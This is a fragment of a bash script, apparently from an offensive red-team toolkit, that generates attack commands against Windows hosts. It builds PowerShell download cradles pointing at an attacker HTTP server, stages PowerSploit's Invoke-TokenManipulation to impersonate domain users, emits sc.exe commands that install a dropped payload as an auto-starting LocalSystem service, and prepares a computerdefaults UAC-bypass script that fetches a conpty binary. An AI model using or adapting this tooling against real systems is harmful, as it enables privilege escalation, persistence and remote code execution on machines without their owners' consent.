        local target_ps_file="schedule_${task_name}_${target_ip}.ps1"
        echo "$powershell_command" > "$target_ps_file"
        output_cmd=$(generate_iwr_cradle "$target_ps_file")
        echo "$output_cmd"
    else
        output_cmd="$powershell_command"
        echo "$output_cmd"
    fi
}

download_token_manipulation() {
    local psfile="/usr/share/windows-resources/powersploit/Exfiltration/Invoke-TokenManipulation.ps1"
    local psfile_basename="$(basename "$psfile")"
    echo "Checking for $psfile_basename"
    if [[ ! -f "$psfile_basename" ]]; then
        cp "$psfile" "$psfile_basename"
    fi
    generate_iwr_cradle "$psfile_basename"
}

get_impersonation_token_manipulation() {
    if [[ -z $username ]]; then
        echo "Username is not set"
        return 1
    fi
    if [[ -z $domain ]]; then
        echo "Domain is not set"
        return 1
    fi
    echo "Invoke-TokenManipulation -ImpersonateUser $domain\\$username"
}

create_modify_service() {
    set_windows_temp_dir
    local service_name="$1"
    if [[ -z "$service_name" ]]; then
        echo "Service name is required"
        return 1
    fi
    if [[ -z $payload_output ]]; then
        echo "Payload output is required"
        return 1
    fi
    if [[ -z $binary_arguments ]]; then
        binary_arguments="--service"
    fi
    local binary_name=$(basename "$payload_output")
    echo "sc.exe --% create $service_name binPath= \"\\\"$temp_dir\\$(basename "$binary_name")\\\" $binary_arguments\""
    echo "sc.exe --% config $service_name binPath= \"\\\"$temp_dir\\$(basename $binary_name)\\\" $binary_arguments\""
    echo "sc.exe config $service_name start= auto"
    echo "sc.exe config $service_name obj= LocalSystem"
    echo "sc.exe start $service_name"
    echo "sc.exe sidtype $service_name none"
}


perform_uac_bypass_computerdefaults() {
    if [[ -z $target_binary ]]; then
        local target_architecture="x86"    
        build_conpty_exe
        target_binary=$target_build_dir/$output_file
    fi
    if [[ -z $target_location ]]; then
        set_windows_temp_dir
        target_location="$temp_dir\\$output_file"
    fi
    echo "target_binary: $target_binary"
    echo "target_location: $target_location"    
    local target_binary_escaped=$(escape_sed $target_binary)
    local target_location_escaped=$(escape_sed $target_location)
    local target_psfile="uac_bypass_computerdefaults_${output_file}.ps1"
    cp $SCRIPTDIR/../ps1/uac_bypass_computerdefaults.ps1 $target_psfile
    sed -i "s/{target_binary}/$target_binary_escaped/g" $target_psfile
    sed -i "s/{target_location}/$target_location_escaped/g" $target_psfile
    sed -i "s/{http_ip}/$http_ip/g" $target_psfile
    sed -i "s/{http_port}/$http_port/g" $target_psfile
    generate_iwr_cradle "$target_psfile"
}